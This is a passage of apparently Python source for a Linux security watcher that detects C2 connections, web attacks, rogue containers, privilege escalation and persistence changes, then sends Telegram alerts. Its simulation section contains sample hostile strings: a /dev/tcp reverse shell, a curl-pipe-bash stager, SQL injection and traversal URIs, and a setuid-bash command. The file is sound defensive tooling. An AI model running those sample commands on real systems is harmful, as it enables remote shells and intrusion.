        threat = inspect_file_for_threat(fpath, max_bytes=cfg["max_file_scan_bytes"])
        if not threat:
            continue

        threat_type, detail = threat
        if now_ts - alerted_files.get(p_str, 0.0) < 3600:
            continue

        size_str = fmt_size(st.st_size)
        file_sha = "-"
        try:
            file_sha = sha256_path(fpath)
        except OSError:
            pass

        action_status = "Alert Only"
        q_path: str | None = None
        if cfg["auto_mitigate"] and not dry_run:
            ok_q, action_status, q_dest, file_sha = quarantine_file(fpath, cfg["quarantine_dir"], detail)
            if ok_q:
                q_path = q_dest
                known.pop(p_str, None)
        elif cfg["auto_mitigate"] and dry_run:
            action_status = "Akan AUTO-KARANTINA (dry-run)"

        msg = format_file_threat_alert(
            cfg["hostname"], p_str, size_str, file_sha, threat_type, detail, action_status, q_path
        )
        monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], msg, dry_run=dry_run)
        alerts.append(msg)
        alerted_files[p_str] = now_ts

    if not dry_run:
        state["known_files"] = {k: v for k, v in known.items() if k in seen_now}
        state["alerted_files"] = {k: ts for k, ts in alerted_files.items() if now_ts - ts < 86400}
    return alerts


# ==============================================================================
# 3. Network C2 Outbound & Rogue Listening Port Detector
# ==============================================================================


def get_listening_tcp_ports() -> list[int]:
    out = monitor._run_cmd(["ss", "-tlnH"], timeout=6)
    ports: set[int] = set()
    for line in out.splitlines():
        parts = line.split()
        if len(parts) < 4:
            continue
        local = parts[3]
        # Skip ephemeral localhost-only ports (e.g. agy/vscode dynamic IPC on 127.0.0.1)
        if local.startswith(("127.", "[::1]")):
            continue
        if ":" in local:
            p_str = local.rsplit(":", 1)[1]
            if p_str.isdigit():
                ports.add(int(p_str))
    return sorted(ports)


def inspect_outbound_c2_sockets() -> list[dict[str, str]]:
    """Detect active outbound TCP connections from shell processes or to known C2 ports."""
    out = monitor._run_cmd(["ss", "-tnpH", "state", "established"], timeout=6)
    findings: list[dict[str, str]] = []
    for line in out.splitlines():
        parts = line.split(None, 4)
        if len(parts) < 4:
            continue
        local, remote = parts[2], parts[3]
        proc_col = parts[4] if len(parts) > 4 else ""
        if ":" not in remote:
            continue
        r_ip, r_port_s = remote.rsplit(":", 1)
        r_ip_clean = r_ip.strip("[]")
        if not r_port_s.isdigit():
            continue
        r_port = int(r_port_s)

        # Ignore localhost & Tailscale internal traffic
        if monitor.is_trusted_ssh_ip(r_ip_clean, ["127.0.0.0/8", "::1/128", "100.64.0.0/10"]):
            continue

        m_proc = re.search(r'\(\("([^"]+)",pid=(\d+)', proc_col)
        comm = m_proc.group(1) if m_proc else "unknown"
        pid = m_proc.group(2) if m_proc else "-"

        if r_port in KNOWN_C2_PORTS:
            findings.append(
                {
                    "reason": f"Koneksi outbound ke port C2/backdoor ({r_port})",
                    "local": local,
                    "remote": remote,
                    "remote_ip": r_ip_clean,
                    "comm": comm,
                    "pid": pid,
                }
            )
        elif comm in SHELL_OUTBOUND_COMMS:
            findings.append(
                {
                    "reason": f"Proses shell ({comm}) membuka koneksi outbound ke IP luar",
                    "local": local,
                    "remote": remote,
                    "remote_ip": r_ip_clean,
                    "comm": comm,
                    "pid": pid,
                }
            )
    return findings


def format_network_c2_alert(
    hostname: str,
    c2_sockets: list[dict[str, str]],
    new_ports: list[int],
    action_status: str = "Alert Only",
    simulated: bool = False,
) -> str:
    mitigated = ("AUTO-KILLED" in action_status) or ("PAUSED" in action_status)
    badge = "CRITICAL · AUTO-MITIGATED" if mitigated else "HIGH · NETWORK ANOMALY"
    icon = "🛡️" if mitigated else "🌐"
    lines = soc_header(icon, badge, "ALERT KONEKSI C2 / PORT ASING", hostname, simulated=simulated)
    if c2_sockets:
        s0 = c2_sockets[0]
        box = [
            f"Proses   : {monitor.trunc(s0['comm'], 16)} (PID {s0['pid']})",
            f"Tujuan   : {monitor.trunc(s0['remote'], 24)}",
            f"Total    : {len(c2_sockets)} koneksi mencurigakan",
            f"Mitigasi : {monitor.trunc(action_status, 24)}",
        ]
        lines.extend(
            [
                "<pre>" + html.escape("\n".join(box)) + "</pre>",
                "",
                f"🔍 <b>Indikasi:</b> {html.escape(s0['reason'])}",
            ]
        )
        cmd_lines = [f"sudo ufw deny out to {s0['remote_ip']}"]
        if not mitigated and s0["pid"] != "-":
            cmd_lines.append(f"sudo kill -9 {s0['pid']}")
    else:
        box = [
            f"Port Baru: {', '.join(str(p) for p in new_ports[:8])}",
            "Bind     : 0.0.0.0 (Publik/LAN)",
            "Status   : Tidak ada di baseline",
        ]
        lines.extend(
            [
                "<pre>" + html.escape("\n".join(box)) + "</pre>",
                "",
                "🔍 <b>Indikasi:</b> Terdeteksi port TCP baru mendadak terbuka (potensi bind shell / service asing).",
            ]
        )
        cmd_lines = [f"sudo ss -tlpn | grep :{new_ports[0]}"]

    lines.extend(["", "⚡ <b>Tindakan Cepat</b>", "<pre>" + html.escape("\n".join(cmd_lines)) + "</pre>"])
    return "\n".join(lines)


def check_network_c2(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    alerts: list[str] = []
    now_ts = time.time()
    alerted_net: dict[str, float] = {
        k: ts for k, ts in state.get("alerted_net", {}).items() if now_ts - ts < 1800
    }

    # 1. Check outbound C2 sockets -> AUTO-KILL / AUTO-PAUSE if high confidence!
    c2_hits = inspect_outbound_c2_sockets()
    fresh_c2 = [h for h in c2_hits if f"c2:{h['remote']}:{h['pid']}" not in alerted_net]
    if fresh_c2:
        action_status = "Alert Only"
        first_pid = fresh_c2[0].get("pid", "-")
        if cfg["auto_mitigate"] and first_pid.isdigit():
            if not dry_run:
                _, action_status, _ = try_kill_process(first_pid)
            else:
                action_status = "Akan AUTO-KILL (dry-run)"
        msg = format_network_c2_alert(cfg["hostname"], fresh_c2, [], action_status=action_status)
        monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], msg, dry_run=dry_run)
        alerts.append(msg)
        for h in fresh_c2:
            alerted_net[f"c2:{h['remote']}:{h['pid']}"] = now_ts

    # 2. Check new unexpected listening ports against baseline
    curr_ports = get_listening_tcp_ports()
    known_ports = set(state.get("known_listen_ports", []))
    if not state.get("initialized", False) or not known_ports:
        if not dry_run:
            state["known_listen_ports"] = curr_ports
    else:
        new_ports = [p for p in curr_ports if p not in known_ports and f"port:{p}" not in alerted_net]
        if new_ports:
            msg = format_network_c2_alert(cfg["hostname"], [], new_ports)
            monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], msg, dry_run=dry_run)
            alerts.append(msg)
            for p in new_ports:
                alerted_net[f"port:{p}"] = now_ts
        if not dry_run:
            state["known_listen_ports"] = sorted(known_ports | set(curr_ports))

    if not dry_run:
        state["alerted_net"] = alerted_net
    return alerts


# ==============================================================================
# 4. Web Attack Detector (SQLi / React2Shell / Node2Shell / Traversal in Nginx)
# ==============================================================================


def analyze_web_log_lines(lines: list[str]) -> dict[str, dict[str, Any]]:
    """Parse access log lines and group detected web attacks by source IP."""
    by_ip: dict[str, dict[str, Any]] = {}
    for line in lines:
        m = NGINX_LOG_RE.match(line.strip())
        if not m:
            continue
        ip = m.group("ip")
        uri = m.group("uri")
        norm_uri = deobfuscate_command(uri)
        matched_cats = [cat for cat, pat in WEB_ATTACK_PATTERNS if pat.search(norm_uri)]
        if not matched_cats:
            continue
        entry = by_ip.setdefault(ip, {"hits": 0, "categories": Counter(), "samples": []})
        entry["hits"] += 1
        for cat in matched_cats:
            entry["categories"][cat] += 1
        if len(entry["samples"]) < 3 and uri not in entry["samples"]:
            entry["samples"].append(uri)
    return by_ip


def format_web_attack_alert(
    hostname: str,
    service: str,
    ip: str,
    hits: int,
    categories: dict[str, int],
    samples: list[str],
    simulated: bool = False,
) -> str:
    top_cats = ", ".join(f"{k} ({v}x)" for k, v in sorted(categories.items(), key=lambda x: -x[1])[:3])
    box = [
        f"IP Penyerang: {ip}",
        f"Layanan     : {service}",
        f"Total Hit   : {hits}x (5 menit terakhir)",
        f"Jenis       : {monitor.trunc(top_cats, 22)}",
    ]
    lines = soc_header("🔥", "HIGH · WEB ATTACK", "ALERT SERANGAN WEB (SQLi / RCE)", hostname, simulated=simulated)
    lines.append("<pre>" + html.escape("\n".join(box)) + "</pre>")
    if samples:
        lines.append("")
        lines.append("🎯 <b>Contoh Payload / URI Target</b>")
        for s in samples[:3]:
            lines.append(f"• <code>{html.escape(monitor.trunc(s, 72))}</code>")
    lines.extend(
        [
            "",
            "⚡ <b>Blokir Cepat (UFW / Cloudflare WAF)</b>",
            f"<pre>sudo ufw deny from {html.escape(ip)}</pre>",
        ]
    )
    return "\n".join(lines)


def check_web_attacks(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    alerts: list[str] = []
    now_ts = time.time()
    alerted_web: dict[str, float] = {
        k: ts for k, ts in state.get("alerted_web", {}).items() if now_ts - ts < 900
    }
    for cname in cfg["web_containers"]:
        out = monitor._run_cmd(["docker", "logs", "--since", "5m", cname], timeout=6)
        if not out:
            continue
        findings = analyze_web_log_lines(out.splitlines())
        for ip, info in findings.items():
            # Alert on >= 2 attack hits or any RCE/SQLi hit immediately
            has_critical = any(
                k in info["categories"] for k in ("SQL Injection", "RCE / React2Shell / Node2Shell / Stager")
            )
            if not has_critical and info["hits"] < 3:
                continue
            key = f"{cname}:{ip}"
            if key in alerted_web:
                continue
            msg = format_web_attack_alert(
                cfg["hostname"], cname, ip, info["hits"], dict(info["categories"]), info["samples"]
            )
            monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], msg, dry_run=dry_run)
            alerts.append(msg)
            alerted_web[key] = now_ts

    if not dry_run:
        state["alerted_web"] = alerted_web
    return alerts


# ==============================================================================
# 5. Rogue Docker Container Watcher
# ==============================================================================


def get_running_containers_map() -> dict[str, str]:
    out = monitor._run_cmd(["docker", "ps", "--format", "{{.Names}}\t{{.Image}}"], timeout=8)
    result: dict[str, str] = {}
    for line in out.splitlines():
        parts = line.strip().split("\t", 1)
        if len(parts) == 2:
            result[parts[0]] = parts[1]
    return result


def inspect_container_risk(name: str, image: str) -> list[str]:
    """Return high-risk indicators for a newly appeared Docker container."""
    risks: list[str] = []
    for pat in MINER_PATTERNS:
        if pat.search(image) or pat.search(name):
            risks.append("image/nama crypto-miner")
            break
    out = monitor._run_cmd(["docker", "inspect", name], timeout=6)
    if out:
        try:
            info = json.loads(out)[0]
            hc = info.get("HostConfig", {})
            if hc.get("Privileged"):
                risks.append("PRIVILEGED mode")
            for m in info.get("Mounts", []):
                src = m.get("Source", "")
                if src in ("/", "/etc", "/root") or "docker.sock" in src:
                    risks.append(f"mount sensitif ({src})")
        except Exception:
            pass
    return risks


def format_rogue_docker_alert(
    hostname: str,
    new_containers: list[tuple[str, str]],
    paused_list: list[str] | None = None,
    risk_notes: list[str] | None = None,
    simulated: bool = False,
) -> str:
    paused_list = paused_list or []
    risk_notes = risk_notes or []
    tbl = [f"{'CONTAINER':<15} IMAGE"]
    for name, img in new_containers[:5]:
        tbl.append(f"{monitor.trunc(name, 15):<15} {monitor.trunc(img, 18)}")
    first_c = new_containers[0][0] if new_containers else "container"
    badge = "CRITICAL · AUTO-PAUSED" if paused_list else "MEDIUM · DOCKER WATCH"
    icon = "🛡️" if paused_list else "🐳"
    lines = soc_header(icon, badge, "ALERT CONTAINER DOCKER BARU", hostname, simulated=simulated)
    lines.extend(
        [
            f"Terdeteksi <b>{len(new_containers)} container baru</b> di luar baseline:",
            "<pre>" + html.escape("\n".join(tbl)) + "</pre>",
        ]
    )
    if paused_list:
        lines.extend(
            [
                "",
                f"🧊 <b>Auto-Mitigasi:</b> Container berisiko tinggi (<code>{html.escape(', '.join(paused_list))}</code>) "
                f"telah <b>OTOMATIS DI-PAUSE</b>!",
            ]
        )
        if risk_notes:
            lines.append(f"🔍 <b>Alasan:</b> {html.escape('; '.join(risk_notes[:3]))}")
        lines.extend(
            [
                "",
                "⚡ <b>Hapus Permanen atau Unpause (Jika Sah)</b>",
                f"<pre>docker rm -f {html.escape(first_c)}\ndocker unpause {html.escape(first_c)}</pre>",
            ]
        )
    else:
        lines.extend(
            [
                "",
                "ℹ️ Abaikan jika Anda sendiri yang baru deploy. Jika bukan Anda, segera hentikan!",
                "",
                "⚡ <b>Hentikan &amp; Inspeksi</b>",
                f"<pre>docker stop {html.escape(first_c)}\ndocker inspect {html.escape(first_c)} | head -n 40</pre>",
            ]
        )
    return "\n".join(lines)


def check_docker_rogue(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    curr = get_running_containers_map()
    prev: dict[str, str] = state.get("known_containers", {})
    if not state.get("initialized", False) or not prev:
        if not dry_run:
            state["known_containers"] = curr
        return []

    added = [(name, img) for name, img in sorted(curr.items()) if name not in prev]
    if not dry_run:
        state["known_containers"] = curr
    if not added:
        return []

    paused_list: list[str] = []
    risk_notes: list[str] = []
    for name, img in added:
        risks = inspect_container_risk(name, img)
        if risks:
            risk_notes.append(f"{name}: {', '.join(risks)}")
            if cfg["auto_mitigate"] and not dry_run:
                ok_p, _ = pause_docker_container(name)
                if ok_p:
                    paused_list.append(name)

    msg = format_rogue_docker_alert(cfg["hostname"], added, paused_list=paused_list, risk_notes=risk_notes)
    monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], msg, dry_run=dry_run)
    return [msg]


# ==============================================================================
# 6. Privilege Escalation & Sudo Abuse Watcher
# ==============================================================================


def analyze_privesc_lines(lines: list[str]) -> list[dict[str, str]]:
    events: list[dict[str, str]] = []
    for line in lines:
        for ev_type, pat in PRIVESC_PATTERNS:
            m = pat.search(line)
            if m:
                gd = m.groupdict()
                events.append(
                    {
                        "type": ev_type,
                        "user": gd.get("user", "-"),
                        "cmd": (gd.get("cmd") or "-").strip(),
                        "raw": line.strip()[:180],
                    }
                )
                break
    return events


def format_privesc_alert(hostname: str, events: list[dict[str, str]], simulated: bool = False) -> str:
    ev = events[0]
    box = [
        f"Jenis   : {monitor.trunc(ev['type'], 24)}",
        f"User    : {ev['user']}",
        f"Kejadian: {len(events)}x terdeteksi",
    ]
    lines = soc_header("🔐", "CRITICAL · PRIV-ESC", "ALERT SUDO / PRIVILEGE ESCALATION", hostname, simulated=simulated)
    lines.extend(
        [
            "<pre>" + html.escape("\n".join(box)) + "</pre>",
            "",
            f"💻 <b>Detail:</b>\n<code>{html.escape(monitor.trunc(ev['cmd'] if ev['cmd'] != '-' else ev['raw'], 180))}</code>",
            "",
            "⚡ <b>Cek Aktivitas User</b>",
            "<pre>who\nlast -n 10\ngrep -i sudo /var/log/auth.log | tail -n 10</pre>",
        ]
    )
    return "\n".join(lines)


def check_privesc(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    log_path: Path = cfg["auth_log_path"]
    if not log_path.is_file():
        return []
    try:
        st = log_path.stat()
    except OSError:
        return []

    inode, size = st.st_ino, st.st_size
    prev_inode = state.get("auth_privesc_inode")
    prev_offset = int(state.get("auth_privesc_offset", 0))

    if prev_inode is None:
        if not dry_run:
            state["auth_privesc_inode"] = inode
            state["auth_privesc_offset"] = size
        return []

    if prev_inode != inode or size < prev_offset:
        prev_offset = 0
    if size == prev_offset:
        return []

    try:
        with open(log_path, "r", encoding="utf-8", errors="replace") as fh:
            fh.seek(prev_offset)
            new_lines = fh.readlines()
            new_offset = fh.tell()
    except OSError:
        return []

    if not dry_run:
        state["auth_privesc_inode"] = inode
        state["auth_privesc_offset"] = new_offset

    events = analyze_privesc_lines(new_lines)
    if not events:
        return []

    msg = format_privesc_alert(cfg["hostname"], events)
    monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], msg, dry_run=dry_run)
    return [msg]


# ==============================================================================
# 7. Persistence / File Integrity Monitoring (FIM)
# ==============================================================================


def snapshot_persistence_hashes() -> dict[str, str]:
    hashes: dict[str, str] = {}
    targets = [
        ("ssh_authorized_keys", Path.home() / ".ssh" / "authorized_keys"),
        ("bashrc", Path.home() / ".bashrc"),
        ("profile", Path.home() / ".profile"),
        ("etc_passwd", Path("/etc/passwd")),
        ("etc_group", Path("/etc/group")),
    ]
    for label, path in targets:
        if path.is_file():
            try:
                hashes[label] = sha256_path(path)
            except OSError:
                pass

    cron_out = monitor._run_cmd(["crontab", "-l"], timeout=5)
    hashes["user_crontab"] = sha256_bytes(cron_out.encode("utf-8"))

    for label, dpath in [
        ("systemd_user_units", Path.home() / ".config" / "systemd" / "user"),
        ("etc_cron_d", Path("/etc/cron.d")),
    ]:
        if dpath.is_dir():
            try:
                entries = sorted(f"{p.name}:{p.stat().st_mtime_ns}" for p in dpath.iterdir() if p.exists())
                hashes[label] = sha256_bytes("\n".join(entries).encode("utf-8"))
            except OSError:
                pass

    return hashes


def format_fim_alert(hostname: str, changes: list[str], simulated: bool = False) -> str:
    box = [f"Total Berubah: {len(changes)} target", "Kategori     : Persistence / FIM"]
    lines = soc_header("🆘", "CRITICAL · PERSISTENCE", "INTEGRITAS FILE SISTEM BERUBAH!", hostname, simulated=simulated)
    lines.append("<pre>" + html.escape("\n".join(box)) + "</pre>")
    lines.append("")
    lines.append("📝 <b>Target Terdampak</b>")
    for c in changes:
        lines.append(f"• <code>{html.escape(c)}</code>")
    lines.extend(
        [
            "",
            "⚠️ Jika bukan Anda yang mengubahnya, segera periksa indikasi penanaman backdoor persistence!",
            "",
            "⚡ <b>Audit Cepat</b>",
            "<pre>crontab -l\ntail -n 10 ~/.ssh/authorized_keys\nwho</pre>",
        ]
    )
    return "\n".join(lines)


def check_persistence(cfg: dict[str, Any], state: dict[str, Any], dry_run: bool) -> list[str]:
    current = snapshot_persistence_hashes()
    prev: dict[str, str] = state.get("fim_hashes", {})

    if not state.get("initialized", False) or not prev:
        if not dry_run:
            state["fim_hashes"] = current
        return []

    changes: list[str] = []
    for k in sorted(set(prev.keys()) | set(current.keys())):
        if prev.get(k) != current.get(k):
            if k not in prev:
                changes.append(f"{k} (BARU)")
            elif k not in current:
                changes.append(f"{k} (DIHAPUS)")
            else:
                changes.append(f"{k} (DIMODIFIKASI)")

    if not dry_run:
        state["fim_hashes"] = current

    if not changes:
        return []

    msg = format_fim_alert(cfg["hostname"], changes)
    monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], msg, dry_run=dry_run)
    return [msg]


# ==============================================================================
# Simulations & CLI
# ==============================================================================


def build_simulation(scenario: str, cfg: dict[str, Any]) -> str:
    hostname = cfg["hostname"]
    if scenario == "revshell":
        finding = {
            "category": "REVERSE SHELL / RCE",
            "severity": "CRITICAL",
            "reason": "Command line teridentifikasi sebagai reverse shell aktif",
            "proc": {
                "pid": "99412",
                "ppid": "88120",
                "user": "www-data",
                "comm": "bash",
                "args": "bash -i >& /dev/tcp/203.0.113.77/4444 0>&1",
                "exe": "/usr/bin/bash",
            },
            "parent": {"pid": "88120", "comm": "php-fpm"},
        }
        return format_process_alert(hostname, finding, "AUTO-KILLED (SIGKILL) ✅", simulated=True)

    if scenario == "dropper":
        finding = {
            "category": "DOWNLOAD-EXEC STAGER / DROPPER",
            "severity": "CRITICAL",
            "reason": "Terdeteksi payload download-and-execute / stager (termasuk teknik obfuscation)",
            "proc": {
                "pid": "99501",
                "ppid": "88120",
                "user": "www-data",
                "comm": "sh",
                "args": "curl -fsSL http://203.0.113.99/p/payload.sh | bash && nslookup test.example.invalid 203.0.113.99",
                "exe": "/usr/bin/dash",
            },
            "parent": {"pid": "88120", "comm": "node"},
        }
        return format_process_alert(hostname, finding, "AUTO-KILLED (SIGKILL) ✅", simulated=True)

    if scenario == "webshell":
        return format_file_threat_alert(
            hostname=hostname,
            file_path="/tmp/invoice_2026.php.xlsx",
            file_size_str="4.2 KB",
            file_sha256="9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
            threat_type="DOUBLE-EXTENSION BACKDOOR",
            detail="Trik ekstensi ganda (invoice_2026.php.xlsx) + payload PHP tersembunyi",
            action_status="AUTO-KARANTINA ✅",
            quarantined_path="/opt/server-guardian/quarantine/20261219_invoice_2026.php.xlsx.quarantined",
            simulated=True,
        )

    if scenario == "c2_net":
        return format_network_c2_alert(
            hostname=hostname,
            c2_sockets=[
                {
                    "reason": "Proses shell (bash) membuka koneksi outbound ke port C2 (4444)",
                    "local": "192.0.2.10:51822",
                    "remote": "203.0.113.77:4444",
                    "remote_ip": "203.0.113.77",
                    "comm": "bash",
                    "pid": "99412",
                }
            ],
            new_ports=[],
            simulated=True,
        )

    if scenario == "web_attack":
        return format_web_attack_alert(
            hostname=hostname,
            service="nginx",
            ip="198.51.100.88",
            hits=14,
            categories={"SQL Injection": 8, "RCE / React2Shell / Node2Shell": 4, "Path Traversal / LFI": 2},
            samples=[
                "/login.php?id=1' UNION SELECT user,pass FROM information_schema.tables--",
                "/api/action?cmd=child_process&x=__proto__",
                "/../../etc/passwd",
            ],
            simulated=True,
        )

    if scenario == "docker_rogue":
        return format_rogue_docker_alert(
            hostname=hostname,
            new_containers=[("sys-update-worker", "unknownrepo/xmrig-alpine:latest")],
            simulated=True,
        )

    if scenario == "privesc":
        return format_privesc_alert(
            hostname=hostname,
            events=[
                {
                    "type": "USER NOT IN SUDOERS",
                    "user": "www-data",
                    "cmd": "/bin/bash -c chmod u+s /bin/bash",
                    "raw": "sudo: www-data : user NOT in sudoers",
                }
            ],
            simulated=True,
        )

    if scenario == "fim":
        return format_fim_alert(
            hostname=hostname,
            changes=["ssh_authorized_keys (DIMODIFIKASI)", "user_crontab (DIMODIFIKASI)"],
            simulated=True,
        )

    raise ValueError(f"Unknown scenario: {scenario}")


def main() -> int:
    parser = argparse.ArgumentParser(description="Active SOC Security Watcher (mances-pc)")
    parser.add_argument("--env", type=Path, default=DEFAULT_ENV_PATH)
    parser.add_argument("--dry-run", action="store_true")
    parser.add_argument("--init-baseline", action="store_true", help="Initialize clean baseline without alerting")
    parser.add_argument("--mode", choices=["all", "fast", "files"], default="all")
    parser.add_argument(
        "--simulate",
        choices=["revshell", "dropper", "webshell", "c2_net", "web_attack", "docker_rogue", "privesc", "fim", "all"],
    )
    parser.add_argument("--send", action="store_true")
    args = parser.parse_args()

    monitor.load_env_file(args.env)
    cfg = get_sec_config()

    if args.simulate:
        scenarios = (
            ["revshell", "dropper", "webshell", "c2_net", "web_attack", "docker_rogue", "privesc", "fim"]
            if args.simulate == "all"
            else [args.simulate]
        )
        ok_all = True
        for idx, sc in enumerate(scenarios):
            msg = build_simulation(sc, cfg)
            ok = monitor.send_telegram(cfg["bot_token"], cfg["chat_id"], msg, dry_run=not args.send)
            ok_all = ok_all and ok
            if args.send and idx < len(scenarios) - 1:
                time.sleep(1.5)
        return 0 if ok_all else 1

    state = load_sec_state(cfg["sec_state_path"])

    if args.init_baseline:
        state["fim_hashes"] = snapshot_persistence_hashes()
        state["known_containers"] = get_running_containers_map()
        state["known_listen_ports"] = get_listening_tcp_ports()
        if cfg["auth_log_path"].is_file():
            st = cfg["auth_log_path"].stat()
            state["auth_privesc_inode"] = st.st_ino
            state["auth_privesc_offset"] = st.st_size
        known: dict[str, int] = {}
        for fpath in _iter_watch_files(cfg["watch_dirs"]):
            try:
                st = fpath.lstat()
                if os.path.isfile(fpath) and not os.path.islink(fpath):
                    known[str(fpath)] = st.st_mtime_ns
            except OSError:
                continue
        state["known_files"] = known
        state["initialized"] = True
        save_sec_state(cfg["sec_state_path"], state)
        print(
            f"Baseline initialized: {len(known)} files, {len(state['fim_hashes'])} FIM targets, "
            f"{len(state['known_containers'])} containers, {len(state['known_listen_ports'])} ports."
        )
        return 0

    if args.mode in ("all", "fast"):
        check_processes(cfg, state, dry_run=args.dry_run)
        check_network_c2(cfg, state, dry_run=args.dry_run)
        check_web_attacks(cfg, state, dry_run=args.dry_run)
        check_docker_rogue(cfg, state, dry_run=args.dry_run)
        check_privesc(cfg, state, dry_run=args.dry_run)
        check_persistence(cfg, state, dry_run=args.dry_run)

    if args.mode in ("all", "files"):
        check_files(cfg, state, dry_run=args.dry_run)

    if not args.dry_run:
        state["initialized"] = True
        save_sec_state(cfg["sec_state_path"], state)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
